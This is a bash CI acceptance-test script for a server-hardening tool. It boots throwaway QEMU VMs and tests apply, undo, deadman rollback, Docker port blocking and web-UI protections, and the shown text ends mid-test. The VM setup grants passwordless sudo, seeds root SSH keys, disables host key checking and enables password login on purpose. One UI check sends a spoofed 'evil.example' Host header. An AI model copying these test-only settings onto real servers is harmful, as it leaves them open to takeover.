#!/bin/bash
# Fast Milestone 2 VM acceptance: one boot, CoW disk, QEMU savevm/loadvm
# between cases. Golden disk cached on disk so boot_golden is skipped on reruns.
# Lockout cases use the Personal profile (real modules), not test.deadman.
#
# Usage: test/guard-m2-fast.sh <guard-bin> <distro>
set -euo pipefail
cd "$(dirname "$0")/.."
bin=${1:?guard binary}
distro=${2:?distro}
IMGDIR=${GUARD_IMAGE_DIR:-/tmp/guard-images}
REPORT=${GUARD_M2_REPORT:-/tmp/guard-m2-report}/$distro
RAM=${GUARD_M2_RAM:-2048}
GOLDEN_DIR=${GUARD_GOLDEN_DIR:-$IMGDIR/m2-golden}
mkdir -p "$REPORT" "$GOLDEN_DIR"
image="$IMGDIR/$distro.qcow2"
[ -f "$bin" ] && [ -f "$image" ] || { echo "need binary and image"; exit 2; }
[ -w /dev/kvm ] || { echo "no kvm"; exit 2; }
command -v jq >/dev/null
command -v cloud-localds >/dev/null
command -v python3 >/dev/null

case "$distro" in
  debian-12) port=2812 ;;
  debian-13) port=2813 ;;
  ubuntu-22.04) port=2822 ;;
  ubuntu-24.04) port=2824 ;;
  *) port=2800 ;;
esac

tmp=$(mktemp -d)
pid=
TIMINGS="$REPORT/timings.txt"
: >"$TIMINGS"
suite_start=$(date +%s)
CACHE_DISK="$GOLDEN_DIR/$distro.qcow2"
STABLE_KEY="$GOLDEN_DIR/ci_ed25519"
if [ ! -f "$STABLE_KEY" ]; then
  ssh-keygen -q -t ed25519 -N "" -f "$STABLE_KEY"
fi
cp -f "$STABLE_KEY" "$tmp/id"
cp -f "$STABLE_KEY.pub" "$tmp/id.pub"
# Windows mounts often leave 0777/0755; OpenSSH refuses those keys.
chmod 600 "$tmp/id"
chmod 644 "$tmp/id.pub"

cleanup() {
  rc=$?
  if [ -n "${pid:-}" ] && kill -0 "$pid" 2>/dev/null; then
    mon_cmd quit || true
    kill "$pid" 2>/dev/null || true
    wait "$pid" 2>/dev/null || true
  fi
  rm -rf "$tmp"
  exit $rc
}
trap cleanup EXIT

die() { echo "FAIL[$distro]: $*" >&2; exit 1; }

mon_cmd() {
  python3 - "$tmp/mon.sock" "$*" <<'PY'
import socket, sys, time
path, cmd = sys.argv[1], sys.argv[2]
deadline = time.time() + 120
while time.time() < deadline:
    try:
        s = socket.socket(socket.AF_UNIX)
        s.settimeout(60)
        s.connect(path)
        break
    except (FileNotFoundError, ConnectionRefusedError, OSError):
        time.sleep(0.1)
else:
    raise SystemExit(f"monitor not ready: {path}")
s.sendall((cmd + "\n").encode())
buf = b""
end = time.time() + 300
while time.time() < end:
    try:
        chunk = s.recv(4096)
    except socket.timeout:
        break
    if not chunk:
        break
    buf += chunk
    if b"(qemu)" in buf:
        break
s.close()
sys.stdout.buffer.write(buf)
PY
}

savevm() { mon_cmd "savevm $1" >/dev/null 2>&1; }
loadvm() { mon_cmd "loadvm $1" >/dev/null 2>&1; }

timed_case() {
  local name=$1
  shift
  local t0 t1
  t0=$(date +%s)
  echo "== [$distro] case: $name"
  "$@"
  t1=$(date +%s)
  echo "TIME[$distro] $name $((t1 - t0))s" | tee -a "$TIMINGS"
}

boot_qemu() {
  local use_seed=${1:-0}
  local drives=(
    -drive "file=$tmp/disk.qcow2,if=virtio,format=qcow2"
  )
  if [ "$use_seed" = 1 ]; then
    drives+=(-drive "file=$tmp/seed.img,if=virtio,format=raw")
  fi
  qemu-system-x86_64 -enable-kvm -cpu host -smp 2 -m "$RAM" \
    "${drives[@]}" \
    -netdev user,id=net0,hostfwd=tcp:127.0.0.1:"$port"-:22 \
    -device virtio-net-pci,netdev=net0 \
    -display none -serial file:"$tmp/console.log" \
    -monitor unix:"$tmp/mon.sock",server,nowait \
    -daemonize -pidfile "$tmp/qemu.pid"
  pid=$(cat "$tmp/qemu.pid")
}

stop_qemu() {
  # Prefer a clean monitor quit, then always ensure the disk lock is released.
  if [ -n "${pid:-}" ]; then
    mon_cmd quit >/dev/null 2>&1 || true
    kill -TERM "$pid" 2>/dev/null || true
  fi
  if [ -f "$tmp/qemu.pid" ]; then
    kill -TERM "$(cat "$tmp/qemu.pid" 2>/dev/null)" 2>/dev/null || true
  fi
  # Daemonized qemu may not be our child; match by this disk path too.
  pkill -f "file=$tmp/disk.qcow2" 2>/dev/null || true
  if command -v fuser >/dev/null 2>&1; then
    fuser -k -TERM "$tmp/disk.qcow2" 2>/dev/null || true
  fi
  local i=0
  while [ -n "${pid:-}" ] && kill -0 "$pid" 2>/dev/null; do
    i=$((i + 1))
    if [ "$i" -gt 25 ]; then
      kill -9 "$pid" 2>/dev/null || true
      pkill -9 -f "file=$tmp/disk.qcow2" 2>/dev/null || true
      break
    fi
    sleep 0.2
  done
  # Wait until qemu-img can open the disk (lock released).
  i=0
  while [ -f "$tmp/disk.qcow2" ]; do
    if qemu-img info "$tmp/disk.qcow2" >/dev/null 2>&1; then
      break
    fi
    i=$((i + 1))
    [ "$i" -le 50 ] || break
    sleep 0.2
  done
  pid=
  rm -f "$tmp/mon.sock" "$tmp/qemu.pid" 2>/dev/null || true
}

sshcfg=$tmp/ssh_config
cat >"$sshcfg" <<EOF
Host vm
  HostName 127.0.0.1
  Port $port
  User ci
  IdentityFile $tmp/id
  IdentitiesOnly yes
  StrictHostKeyChecking no
  UserKnownHostsFile /dev/null
  LogLevel ERROR
  ConnectTimeout 5
EOF
vm() { ssh -F "$sshcfg" -o BatchMode=yes vm "$@"; }
wait_ssh() {
  local limit=$1 i=0
  until vm true 2>/dev/null; do
    i=$((i + 3)); [ "$i" -lt "$limit" ] || die "no ssh after ${limit}s"
    sleep 3
  done
}
run_remote() {
  scp -F "$sshcfg" -o BatchMode=yes "$1" "vm:/tmp/$(basename "$1")" >/dev/null
  vm sudo bash "/tmp/$(basename "$1")"
}

# Apply holds the engine lock while waiting for confirm, so `guard history`
# blocks. Detect pending from apply's own stdout instead.
apply_is_pending() {
  vm grep -q 'waiting for a confirm' /tmp/g-apply.out 2>/dev/null \
    || vm grep -q 'Changes are live' /tmp/g-apply.out 2>/dev/null
}

expect_pending() {
  local i=0
  until apply_is_pending; do
    i=$((i + 1))
    if [ "$i" -gt 180 ]; then
      vm cat /tmp/g-apply.out 2>/dev/null || true
      vm cat /tmp/g-apply.rc 2>/dev/null || true
      die "not pending"
    fi
    if rc=$(vm cat /tmp/g-apply.rc 2>/dev/null) && [ -n "$rc" ]; then
      vm cat /tmp/g-apply.out 2>/dev/null || true
      die "apply exited rc=$rc before pending"
    fi
    sleep 1
  done
}

bg_apply() {
  local apply_args=$1
  # Host-side background SSH keeps apply under an sshd session (session keys)
  # while this harness polls the out file on short separate connections.
  vm "rm -f /tmp/g-apply.rc /tmp/g-apply.out /tmp/g-apply.pid"
  ssh -F "$sshcfg" -o BatchMode=yes vm \
    "sudo guard apply --yes ${apply_args} >/tmp/g-apply.out 2>&1; echo \$? >/tmp/g-apply.rc" \
    </dev/null >/dev/null 2>&1 &
  echo $! >"$tmp/apply-ssh.pid"
  expect_pending
}

wait_apply_rc() {
  local want=$1 i=0 rc
  until rc=$(vm cat /tmp/g-apply.rc 2>/dev/null) && [ -n "$rc" ]; do
    i=$((i + 1)); [ "$i" -le 180 ] || die "no apply rc"
    sleep 1
  done
  [ "$rc" -eq "$want" ] || { vm cat /tmp/g-apply.out || true; die "apply rc $rc want $want"; }
  if [ -f "$tmp/apply-ssh.pid" ]; then
    wait "$(cat "$tmp/apply-ssh.pid")" 2>/dev/null || true
    rm -f "$tmp/apply-ssh.pid"
  fi
}

self_ip() { vm ip -4 -o route get 192.0.2.1 | sed -n 's/.* src \([0-9.]*\).*/\1/p'; }
confirm_new() {
  local ip; ip=$(self_ip); [ -n "$ip" ] || die "no self_ip"
  # Personal creates sysadmin and requires that account for confirm.
  vm "/tmp/g-ssh -o ControlPath=none sysadmin@$ip sudo guard confirm"
}

install_guard_helpers() {
  scp -F "$sshcfg" -o BatchMode=yes "$bin" vm:/tmp/guard
  vm sudo install -m 0755 /tmp/guard /usr/local/bin/guard
  scp -F "$sshcfg" -o BatchMode=yes "$tmp/id" "$tmp/id.pub" vm:/tmp/
  vm 'mkdir -p ~/.ssh; cp /tmp/id ~/.ssh/id_ed25519; cp /tmp/id.pub ~/.ssh/id_ed25519.pub; chmod 600 ~/.ssh/id_ed25519'
  # Ensure ci can accept the test key (golden may already); also seed root so a
  # detached apply that falls back to root still has a key to copy.
  # Pre-create Personal's sysadmin so apply does not useradd under RAM pressure.
  vm 'cat /tmp/id.pub >> ~/.ssh/authorized_keys
      sort -u ~/.ssh/authorized_keys -o ~/.ssh/authorized_keys
      chmod 600 ~/.ssh/authorized_keys
      sudo mkdir -p /root/.ssh
      sudo cp -f /home/ci/.ssh/authorized_keys /root/.ssh/authorized_keys
      sudo chmod 600 /root/.ssh/authorized_keys
      if ! id -u sysadmin >/dev/null 2>&1; then sudo useradd -m -s /bin/bash sysadmin; fi
      sudo install -d -m 0700 -o sysadmin -g sysadmin /home/sysadmin/.ssh
      sudo cp -f /home/ci/.ssh/authorized_keys /home/sysadmin/.ssh/authorized_keys
      sudo chown sysadmin:sysadmin /home/sysadmin/.ssh/authorized_keys
      sudo chmod 600 /home/sysadmin/.ssh/authorized_keys
      sudo usermod -aG sudo sysadmin 2>/dev/null || true
      echo "sysadmin ALL=(ALL:ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/90-ci-sysadmin >/dev/null
      sudo chmod 440 /etc/sudoers.d/90-ci-sysadmin'
  vm 'cat >/tmp/g-ssh <<EOF
#!/bin/bash
exec ssh -i /home/ci/.ssh/id_ed25519 -o BatchMode=yes -o IdentitiesOnly=yes \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "\$@"
EOF
chmod +x /tmp/g-ssh'
}

full_snap_script() {
  cat >"$tmp/snap.sh" <<'SNAP'
#!/bin/bash
set -euo pipefail
hash_file() { sha256sum "$1" | awk '{print $1}'; }
echo "=== sshd -T ==="
sshd -T 2>/dev/null | sort || true
echo "=== nft ==="
# Drop packet/byte counters; also omit Docker tables (docker mutates them
# while Personal runs). Compare Guard/host firewall identity, not Docker.
if nft list ruleset >/tmp/nft-raw.txt 2>/dev/null; then
  python3 - <<'PY'
import re
from pathlib import Path
text = Path("/tmp/nft-raw.txt").read_text(errors="replace")
text = re.sub(r"packets [0-9]+ bytes [0-9]+", "packets X bytes X", text)
out, i = [], 0
while True:
    m = re.search(r"(?m)^table\s+\S+\s+\S+\s*\{", text[i:])
    if not m:
        out.append(text[i:])
        break
    start = i + m.start()
    out.append(text[i:start])
    j = i + m.end() - 1
    depth = 0
    while j < len(text):
        if text[j] == "{":
            depth += 1
        elif text[j] == "}":
            depth -= 1
            if depth == 0:
                j += 1
                break
        j += 1
    block = text[start:j]
    if not re.search(r"(?i)docker", block):
        out.append(block)
    i = j
print("".join(out), end="")
PY
else
  echo "(no nft)"
fi
echo "=== files ==="
# Managed config only. Skip /var/lib/vps-ready (txn history) and the
# deadman unit file (left installed after undo by design).
for p in /etc/ssh/sshd_config /etc/ssh/sshd_config.d /etc/sysctl.d /etc/apt/apt.conf.d \
         /etc/nftables.conf /etc/vps-ready /etc/fail2ban/jail.d \
         /etc/systemd/system/vps-ready-firewall.service; do
  [ -e "$p" ] || continue
  if [ -d "$p" ]; then
    find "$p" -type f 2>/dev/null | sort | while read -r f; do
      printf '%s|%s|%s|%s\n' "$f" "$(stat -c '%a' "$f")" "$(stat -c '%u:%g' "$f")" "$(hash_file "$f")"
    done
  elif [ -f "$p" ]; then
    printf '%s|%s|%s|%s\n' "$p" "$(stat -c '%a' "$p")" "$(stat -c '%u:%g' "$p")" "$(hash_file "$p")"
  fi
done
SNAP
}

compare_snaps() {
  local before=$1 after=$2 label=$3
  REPORT_BEFORE="$before" REPORT_AFTER="$after" LABEL="$label" python3 - <<'PY'
import os, re, sys
from pathlib import Path
b = Path(os.environ["REPORT_BEFORE"]).read_text(errors="replace")
a = Path(os.environ["REPORT_AFTER"]).read_text(errors="replace")
label = os.environ["LABEL"]

def section(t, name):
    out = []
    grab = False
    for ln in t.splitlines():
        if ln.startswith("=== "):
            grab = ln.strip() == f"=== {name} ==="
            continue
        if grab:
            out.append(ln)
    return out

def norm_nft(lines):
    # Counters, blank lines, and empty accept-all tables (often present before
    # reboot and absent after) are not Guard firewall identity.
    text = "\n".join(
        re.sub(r"packets [0-9]+ bytes [0-9]+", "packets X bytes X", ln)
        for ln in lines
    )
    text = re.sub(
        r"(?ms)^table\s+\S+\s+\S+\s*\{\s*"
        r"(?:chain\s+\S+\s*\{\s*"
        r"type\s+filter\s+hook\s+\S+\s+priority\s+\S+;\s*policy\s+accept;\s*"
        r"\}\s*)+\}\s*",
        "",
        text,
    )
    return [ln for ln in text.splitlines() if ln.strip()]

sb, sa = section(b, "sshd -T"), section(a, "sshd -T")
nb, na = norm_nft(section(b, "nft")), norm_nft(section(a, "nft"))
fb, fa = section(b, "files"), section(a, "files")
ok = True
if sb != sa:
    print(f"FAIL {label}: sshd -T differs"); ok = False
if nb != na:
    print(f"FAIL {label}: nft differs"); ok = False
if fb != fa:
    print(f"FAIL {label}: file hash/mode/owner differs"); ok = False
    for line in sorted(set(fb) ^ set(fa)):
        print(" ", line)
if not ok:
    sys.exit(1)
print(f"{label}: sshd -T, nft, files identical")
PY
}

compare_sshd_nft() {
  local before=$1 after=$2 label=$3
  REPORT_BEFORE="$before" REPORT_AFTER="$after" LABEL="$label" python3 - <<'PY'
import os, re, sys
from pathlib import Path
b = Path(os.environ["REPORT_BEFORE"]).read_text(errors="replace")
a = Path(os.environ["REPORT_AFTER"]).read_text(errors="replace")
label = os.environ["LABEL"]

def section(t, name):
    out = []
    grab = False
    for ln in t.splitlines():
        if ln.startswith("=== "):
            grab = ln.strip() == f"=== {name} ==="
            continue
        if grab:
            out.append(ln)
    return out

def norm_nft(lines):
    text = "\n".join(
        re.sub(r"packets [0-9]+ bytes [0-9]+", "packets X bytes X", ln)
        for ln in lines
    )
    text = re.sub(
        r"(?ms)^table\s+\S+\s+\S+\s*\{\s*"
        r"(?:chain\s+\S+\s*\{\s*"
        r"type\s+filter\s+hook\s+\S+\s+priority\s+\S+;\s*policy\s+accept;\s*"
        r"\}\s*)+\}\s*",
        "",
        text,
    )
    return [ln for ln in text.splitlines() if ln.strip()]

if section(b, "sshd -T") != section(a, "sshd -T"):
    print(f"FAIL {label}: sshd -T differs"); sys.exit(1)
if norm_nft(section(b, "nft")) != norm_nft(section(a, "nft")):
    print(f"FAIL {label}: nft differs"); sys.exit(1)
print(f"{label}: sshd -T and nft restored")
PY
}

revert() {
  vm sudo bash -c 'pkill -x guard 2>/dev/null || true' 2>/dev/null || true
  loadvm ready
  # loadvm can leave sshd slow under parallel memory pressure.
  wait_ssh 180
  if vm sudo test -d /var/lib/vps-ready/txns 2>/dev/null; then
    n=$(vm sudo bash -c 'ls /var/lib/vps-ready/txns 2>/dev/null | wc -l' || echo 0)
    if [ "${n:-0}" -gt 0 ]; then
      die "loadvm ready left $n txn dirs (snapshot restore failed)"
    fi
  fi
}

# --- boot + golden (or restore cached golden disk) ------------------------
boot_t0=$(date +%s)
echo "== [$distro] boot + golden setup"

if [ -f "$CACHE_DISK" ]; then
  echo "[$distro] using cached golden disk $CACHE_DISK"
  qemu-img create -q -f qcow2 -F qcow2 -b "$(realpath "$CACHE_DISK")" "$tmp/disk.qcow2" 20G
  boot_qemu 0
  wait_ssh 180
  install_guard_helpers
  echo "== [$distro] savevm ready (from cache)"
  savevm ready
  boot_t1=$(date +%s)
  echo "TIME[$distro] boot_golden $((boot_t1 - boot_t0))s" | tee -a "$TIMINGS"
else
  cat >"$tmp/user-data" <<EOF
#cloud-config
users:
  - name: ci
    shell: /bin/bash
    sudo: ALL=(ALL) NOPASSWD:ALL
    ssh_authorized_keys:
      - $(cat "$tmp/id.pub")
packages: [ufw, jq, curl, ca-certificates, nftables]
write_files:
  - path: /etc/apt/apt.conf.d/80ci
    content: |
      Acquire::Retries "5";
      Acquire::http::Timeout "30";
runcmd:
  - ufw allow 22/tcp || true
  - ufw --force disable || true
EOF
  printf 'instance-id: guard-m2f-%s\nlocal-hostname: guard-m2\n' "$distro" >"$tmp/meta-data"
  cloud-localds "$tmp/seed.img" "$tmp/user-data" "$tmp/meta-data"
  qemu-img create -q -f qcow2 -F qcow2 -b "$(realpath "$image")" "$tmp/disk.qcow2" 20G
  boot_qemu 1
  # First cloud-init boot can be slow under memory pressure; allow 10m.
  wait_ssh 600
  vm sudo cloud-init status --wait 2>/dev/null || true
  install_guard_helpers

  cat >"$tmp/golden-docker.sh" <<'DK'
#!/bin/bash
set -euo pipefail
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq --no-install-recommends docker.io \
  || apt-get install -y -qq --no-install-recommends docker-ce || true
apt-get install -y -qq --no-install-recommends docker-cli 2>/dev/null || true
# Personal ssh.bruteforce needs fail2ban + python3-systemd on Debian family.
apt-get install -y -qq --no-install-recommends fail2ban python3-systemd || true
systemctl enable --now docker 2>/dev/null || true
if ! command -v docker >/dev/null && [ ! -x /usr/bin/docker ]; then
  curl -fsSL -o /tmp/docker.tgz \
    https://download.docker.com/linux/static/stable/x86_64/docker-27.3.1.tgz
  tar -xzf /tmp/docker.tgz -C /tmp
  install -m 0755 /tmp/docker/docker /usr/local/bin/docke
fi
DOCKER_BIN=$(command -v docker || echo /usr/local/bin/docker)
"$DOCKER_BIN" pull redis:7-alpine >/tmp/redis-pull.log 2>&1 || \
  "$DOCKER_BIN" pull redis >/tmp/redis-pull.log 2>&1 || true
DK
  run_remote "$tmp/golden-docker.sh" || echo "[$distro] docker/fail2ban golden soft-fail"

  vm sudo guard version --json >"$REPORT/version.json"
  grep -q '"version"' "$REPORT/version.json" || die "version json"
  out=$(vm sudo guard rollback --help 2>&1) || true
  echo "$out" | grep -qiE 'transaction|Undo|rollback' || die "rollback not forwarded"

  echo "== [$distro] persist golden disk cache"
  vm sudo sync
  savevm ready
  stop_qemu
  # Flatten to a standalone qcow2 so the cache does not depend on /tmp overlays.
  qemu-img convert -O qcow2 "$tmp/disk.qcow2" "$CACHE_DISK"
  rm -f "$tmp/disk.qcow2"
  qemu-img create -q -f qcow2 -F qcow2 -b "$(realpath "$CACHE_DISK")" "$tmp/disk.qcow2" 20G
  boot_qemu 0
  wait_ssh 180
  install_guard_helpers
  savevm ready
  boot_t1=$(date +%s)
  echo "TIME[$distro] boot_golden $((boot_t1 - boot_t0))s" | tee -a "$TIMINGS"
fi

if [ "${GUARD_M2_GOLDEN_ONLY:-0}" = 1 ]; then
  echo "OK [$distro] golden cached at $CACHE_DISK (GUARD_M2_GOLDEN_ONLY=1)"
  exit 0
fi

# --- cases ----------------------------------------------------------------

case_personal_apply_undo() {
  # Freeze Docker so its nft tables do not drift during apply/undo.
  vm sudo systemctl stop docker 2>/dev/null || true
  full_snap_script
  run_remote "$tmp/snap.sh" >"$REPORT/personal-before.txt"
  bg_apply "--profile personal --deadman 2m"
  sleep 2
  confirm_new >"$REPORT/personal-confirm.txt" 2>&1 || {
    cat "$REPORT/personal-confirm.txt"; die "personal confirm failed";
  }
  wait_apply_rc 0
  vm cat /tmp/g-apply.out >"$REPORT/personal-apply-output.txt" 2>/dev/null || true
  grep -q "Read back from the system just now" "$REPORT/personal-apply-output.txt" || die "apply printed no read-back"
  grep -q "DID NOT TAKE EFFECT" "$REPORT/personal-apply-output.txt" && { cat "$REPORT/personal-apply-output.txt"; die "a fix did not take effect"; }
  vm sudo guard undo --last >"$REPORT/personal-undo.txt" 2>&1
  run_remote "$tmp/snap.sh" >"$REPORT/personal-after-undo.txt"
  compare_snaps "$REPORT/personal-before.txt" "$REPORT/personal-after-undo.txt" "personal_apply_undo"
}

case_personal_not_confirmed() {
  full_snap_script
  run_remote "$tmp/snap.sh" >"$REPORT/personal-nc-before.txt"
  bg_apply "--profile personal --deadman 1m"
  local i=0
  until vm sudo guard history --json >"$tmp/history.json" 2>/dev/null \
      && jq -e '.[0].state == "rolled-back"' "$tmp/history.json" >/dev/null; do
    i=$((i + 5)); [ "$i" -le 100 ] || die "personal not rolled-back after 1m"
    sleep 5
  done
  wait_apply_rc 1
  run_remote "$tmp/snap.sh" >"$REPORT/personal-nc-after.txt"
  compare_sshd_nft "$REPORT/personal-nc-before.txt" "$REPORT/personal-nc-after.txt" "personal_not_confirmed"
  vm true || die "fresh ssh after deadman timeout failed"
  echo "personal_not_confirmed: key login ok"
}

case_personal_reboot() {
  full_snap_script
  run_remote "$tmp/snap.sh" >"$REPORT/personal-rb-before.txt"
  bg_apply "--profile personal --deadman 1m"
  local old i j new
  old=$(vm cat /proc/sys/kernel/random/boot_id)
  vm sudo systemd-run -q --on-active=1 systemctl reboot || true
  i=0
  until new=$(vm cat /proc/sys/kernel/random/boot_id 2>/dev/null) && [ "$new" != "$old" ]; do
    i=$((i + 3)); [ "$i" -lt 180 ] || die "no reboot"; sleep 3
  done
  j=0
  until vm sudo guard history --json >"$tmp/history.json" 2>/dev/null \
      && jq -e '.[0].state == "rolled-back"' "$tmp/history.json" >/dev/null; do
    j=$((j + 2)); [ "$j" -le 90 ] || die "not rolled-back after reboot"; sleep 2
  done
  run_remote "$tmp/snap.sh" >"$REPORT/personal-rb-after.txt"
  compare_sshd_nft "$REPORT/personal-rb-before.txt" "$REPORT/personal-rb-after.txt" "personal_reboot"
  vm true || die "fresh ssh after personal reboot rollback failed"
  echo "personal_reboot ok boot~${i}s rollback~${j}s"
}

case_personal_same_session_confirm() {
  vm sudo bash -c 'pkill -x guard 2>/dev/null || true
    guard undo --last >/dev/null 2>&1 || true' || true
  vm "rm -f /tmp/g-same.rc /tmp/g-apply.rc /tmp/g-apply.out /tmp/g-same.out"
  # One SSH session: start apply, wait for its stdout (not history — lock),
  # then confirm from the SAME session (must be refused).
  cat >"$tmp/g-same.sh" <<'SH'
#!/bin/bash
sudo guard apply --yes --profile personal --deadman 1m >/tmp/g-apply.out 2>&1 &
apid=$!
for i in $(seq 1 120); do
  if grep -qE "waiting for a confirm:|Changes are live" /tmp/g-apply.out 2>/dev/null; then
    break
  fi
  if ! kill -0 $apid 2>/dev/null; then
    echo "apply exited before pending" >/tmp/g-same.out
    echo 99 >/tmp/g-same.rc
    wait $apid
    echo $? >/tmp/g-apply.rc
    exit 0
  fi
  sleep 1
done
sudo guard confirm >/tmp/g-same.out 2>&1
echo $? >/tmp/g-same.rc
wait $apid
echo $? >/tmp/g-apply.rc
SH
  scp -F "$sshcfg" -o BatchMode=yes "$tmp/g-same.sh" vm:/tmp/g-same.sh >/dev/null
  # Keep under this login's sshd tree (session keys + same-session confirm).
  vm "chmod +x /tmp/g-same.sh && bash /tmp/g-same.sh"
  local i=0 same_rc
  until same_rc=$(vm cat /tmp/g-same.rc 2>/dev/null) && [ -n "$same_rc" ]; do
    i=$((i + 1)); [ "$i" -le 180 ] || die "no same-session rc"; sleep 1
  done
  [ "$same_rc" -ne 0 ] || die "same session confirm succeeded for Personal"
  vm cat /tmp/g-same.out | tee "$REPORT/personal-same.txt" || true
  # Clear pending so revert is clean.
  confirm_new >/dev/null 2>&1 || vm sudo guard undo --last >/dev/null 2>&1 || true
  echo "personal_same_session_confirm refused rc=$same_rc"
}

case_docker_publish() {
  cat >"$tmp/docker.sh" <<'DK'
#!/bin/bash
set -euo pipefail
DOCKER_BIN=$(command -v docker || echo /usr/local/bin/docker)
systemctl start docker 2>/dev/null || true
"$DOCKER_BIN" rm -f guard-redis 2>/dev/null || true
"$DOCKER_BIN" run -d --name guard-redis -p 16379:6379 redis:7-alpine \
  || "$DOCKER_BIN" run -d --name guard-redis -p 16379:6379 redis
sleep 2
ss -lntp | grep 16379
DK
  run_remote "$tmp/docker.sh"
  # Snapshot AFTER the publish is up so undo compares against the same Docker nft.
  full_snap_script
  run_remote "$tmp/snap.sh" >"$REPORT/docker-nft-before.txt"
  bg_apply "--module firewall.inbound --deadman 1m"
  cat >"$tmp/docker-check.sh" <<'DKC'
#!/bin/bash
set -euo pipefail
blocked=0
# Firewall apply should insert a DOCKER-USER / inet filter drop for published ports.
if iptables -L DOCKER-USER -n 2>/dev/null | grep -E 'DROP|REJECT'; then
  echo "DOCKER-USER has DROP/REJECT"; blocked=1
fi
if nft list ruleset 2>/dev/null | grep -iE 'DOCKER-USER|vps_ready' | head -n 20; then
  echo "nft has Guard/DOCKER-USER rules"; blocked=1
fi
# Reachability from the guest's non-docker path is blocked (published port filtered).
if ! timeout 2 bash -c 'echo >/dev/tcp/127.0.0.1/16379' 2>/dev/null; then
  echo "127.0.0.1:16379 not accepting (blocked or filtered)"; blocked=1
fi
[ "$blocked" -eq 1 ] || { echo "FAIL: published port not blocked"; exit 1; }
DKC
  run_remote "$tmp/docker-check.sh" | tee "$REPORT/docker-block.txt"
  # Undo while pending (or after): leave the published container running.
  vm sudo bash -c 'pkill -x guard 2>/dev/null || true; sleep 1
    guard undo --last' >"$REPORT/docker-undo.txt" 2>&1 || true
  if [ -f "$tmp/apply-ssh.pid" ]; then
    wait "$(cat "$tmp/apply-ssh.pid")" 2>/dev/null || true
    rm -f "$tmp/apply-ssh.pid"
  fi
  run_remote "$tmp/snap.sh" >"$REPORT/docker-nft-after-undo.txt"
  compare_sshd_nft "$REPORT/docker-nft-before.txt" "$REPORT/docker-nft-after-undo.txt" "docker_publish_undo"
}

case_password_refuse() {
  vm sudo bash -c 'mkdir -p /etc/ssh/sshd_config.d /root/.ssh
printf "PasswordAuthentication yes\nPermitRootLogin yes\n" >/etc/ssh/sshd_config.d/00-pw.conf
: >/root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys
systemctl restart ssh 2>/dev/null || systemctl restart sshd 2>/dev/null || true'
  set +e
  vm sudo guard apply --module ssh.server --yes --deadman off >"$REPORT/pw-apply.txt" 2>&1
  rc=$?
  set -e
  if grep -qiE 'authorized_keys|password|refused|cannot|need|no key|lock|explicit' "$REPORT/pw-apply.txt"; then
    echo "password refuse ok rc=$rc"
  elif [ "$rc" -ne 0 ]; then
    echo "password refuse exit $rc"
  else
    pa=$(vm sudo sshd -T 2>/dev/null | awk '/^passwordauthentication /{print $2}')
    [ "$pa" = "yes" ] || die "left passwordauthentication=$pa"
  fi
}

case_ufw_refuse() {
  vm sudo bash -c '/usr/sbin/ufw allow 22/tcp || true; /usr/sbin/ufw --force enable; /usr/sbin/ufw status | head'
  set +e
  vm sudo guard apply --module firewall.inbound --yes --deadman off >"$REPORT/ufw-apply.txt" 2>&1
  ufw_rc=$?
  set -e
  grep -qiE 'ufw|firewalld|refused|cannot' "$REPORT/ufw-apply.txt" \
    || [ "$ufw_rc" -ne 0 ] || die "ufw should refuse firewall apply"
  vm sudo /usr/sbin/ufw --force disable || true
  echo "ufw refuse ok rc=$ufw_rc"
}

case_module_deadman_refuse() {
  # Without explicit --deadman on argv, lockout modules are refused.
  set +e
  vm sudo guard apply --module ssh.server --yes >"$REPORT/mod-refuse.txt" 2>&1
  rc=$?
  set -e
  [ "$rc" -ne 0 ] || die "bare --module ssh.server should refuse without explicit --deadman"
  grep -qiE 'deadman|refusing|explicit|lockout' "$REPORT/mod-refuse.txt" \
    || die "refuse message missing"
  echo "module deadman refuse ok rc=$rc"
}

case_ui() {
  # Milestone 3a: `guard ui` over loopback, every screen, one fix, one undo.
  cat >"$tmp/ui-test.sh" <<'UI'
#!/bin/bash
set -u
fail() { echo "UIFAIL: $*"; exit 1; }
code_of() { curl -s -o /dev/null -w '%{http_code}' "$@"; }
pkill -f 'guard ui' 2>/dev/null || true
rm -f /run/guard-ui.sock
setsid nohup guard ui --port 7420 >/tmp/ui.out 2>&1 </dev/null &
for i in $(seq 1 30); do grep -q 'enter?code=' /tmp/ui.out && break; sleep 1; done
CODE=$(sed -n 's/.*enter?code=\([0-9a-f]*\).*/\1/p' /tmp/ui.out | head -1)
[ -n "$CODE" ] || { cat /tmp/ui.out; fail "no code printed"; }
B=http://127.0.0.1:7420
J=/tmp/ui-jar
rm -f $J
ps -eo user:20,args | grep 'guard ui-web' | grep -v grep | grep -q '^nobody' || fail "web process is not nobody"
[ "$(code_of -H 'Host: evil.example' $B/)" = 421 ] || fail "bad Host not refused"
[ "$(code_of $B/fixes)" = 401 ] || fail "page open without a session"
[ "$(code_of -c $J "$B/enter?code=$CODE")" = 303 ] || fail "login failed"
[ "$(code_of "$B/enter?code=$CODE")" = 401 ] || fail "code reusable"
[ "$(code_of $B/app.js)" = 200 ] || fail "app.js not served"
[ "$(code_of $B/app.css)" = 200 ] || fail "app.css not served"
for p in / /fixes /monitor /addons /traps /updates /history /settings /change-purpose /emergency; do
  [ "$(code_of -b $J $B$p)" = 200 ] || fail "page $p not 200 (before check)"
done
page=$(curl -s -b $J $B/)
# First run: the purpose question comes first, then the first check.
echo "$page" | grep -q 'What is this server for?' || fail "purpose question missing on first run"
CSRF=$(echo "$page" | sed -n 's/.*name="csrf" value="\([0-9a-f]*\)".*/\1/p' | head -1)
[ -n "$CSRF" ] || fail "no csrf"
[ "$(code_of -b $J -d "csrf=$CSRF&purpose=personal" $B/purpose)" = 403 ] || fail "purpose POST without Origin accepted"
[ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF&purpose=personal" $B/purpose)" = 303 ] || fail "purpose not saved"
page=$(curl -s -b $J $B/)
echo "$page" | grep -q 'Run the first check' || fail "first-check screen missing after the purpose was chosen"
curl -s -b $J $B/settings | grep -q 'Personal or hobby' || fail "chosen purpose not shown in Settings"
[ "$(code_of -b $J -d "csrf=$CSRF" $B/check)" = 403 ] || fail "POST without Origin accepted"
[ "$(code_of -b $J -H "Origin: $B" -d "csrf=bad" $B/check)" = 403 ] || fail "POST with bad csrf accepted"
